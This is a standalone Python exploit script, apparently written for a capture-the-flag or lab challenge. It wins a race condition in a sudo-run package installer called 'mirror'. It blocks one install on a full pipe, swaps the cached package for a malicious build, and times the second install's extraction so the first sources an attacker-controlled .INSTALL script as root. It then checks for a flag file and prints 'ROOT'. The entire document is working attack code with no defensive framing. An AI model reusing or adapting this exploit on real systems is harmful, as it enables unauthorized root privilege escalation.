#!/usr/bin/env python3
"""Run as builder: argv[1] = B package built by build_race.py. Races two sudo installs."""
import fcntl, os, shutil, subprocess, sys, time
PKG = "alpha-motd"; FN = "alpha-motd-1.2.0.pkg.tar.xz"
CACHE = "/var/cache/mirror/pkg/" + FN
evil = sys.argv[1]
def bsdtar_running():
    for p in os.listdir("/proc"):
        if p.isdigit():
            try:
                if open(f"/proc/{p}/cmdline", "rb").read().startswith(b"/usr/bin/bsdtar\0-xf"):
                    return True
            except OSError:
                pass
    return False
for attempt in range(1, int(os.environ.get("ATTEMPTS", "30")) + 1):
    if os.path.exists("/tmp/race_out"): os.rename("/tmp/race_out", f"/tmp/race_old_{os.getpid()}_{attempt}")
    os.mkdir("/tmp/race_out"); os.chmod("/tmp/race_out", 0o777)
    tmp = CACHE + ".new"
    shutil.copyfile("/srv/mirror/repo/" + FN, tmp); os.chmod(tmp, 0o644); os.replace(tmp, CACHE)
    r, w = os.pipe()
    fl = fcntl.fcntl(w, fcntl.F_GETFL); fcntl.fcntl(w, fcntl.F_SETFL, fl | os.O_NONBLOCK)
    try:
        while True: os.write(w, b"x" * 4096)
    except BlockingIOError:
        pass
    try:
        while True: os.write(w, b"x")
    except BlockingIOError:
        pass
    fcntl.fcntl(w, fcntl.F_SETFL, fl)
    a = subprocess.Popen(["sudo", "mirror", "install", PKG], stdout=w, stderr=subprocess.DEVNULL)
    os.close(w)
    time.sleep(1.5)                       # A: verified genuine, copied payload, blocked in print()
    shutil.copyfile(evil, tmp); os.chmod(tmp, 0o644); os.replace(tmp, CACHE)
    b = subprocess.Popen(["sudo", "mirror", "install", PKG], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    t0 = time.time()
    while not bsdtar_running() and time.time() - t0 < 20: time.sleep(0.001)
    time.sleep(0.02 * (attempt % 5))      # B's bsdtar has written the evil .INSTALL, now on padding
    os.set_blocking(r, False)
    while True:                           # release A: it sources ./.INSTALL from B's fresh work dir
        try:
            if not os.read(r, 1 << 16): break
        except BlockingIOError:
            if a.poll() is not None: break
            time.sleep(0.001)
    a.wait(); b.wait(); os.close(r)
    if os.path.exists("/tmp/race_out/flag"):
        print(f"attempt {attempt}: ROOT"); print(open("/tmp/race_out/id").read().strip()); print(open("/tmp/race_out/flag").read().strip())
        break
    print(f"attempt {attempt}: miss (A rc={a.returncode}, B rc={b.returncode})")
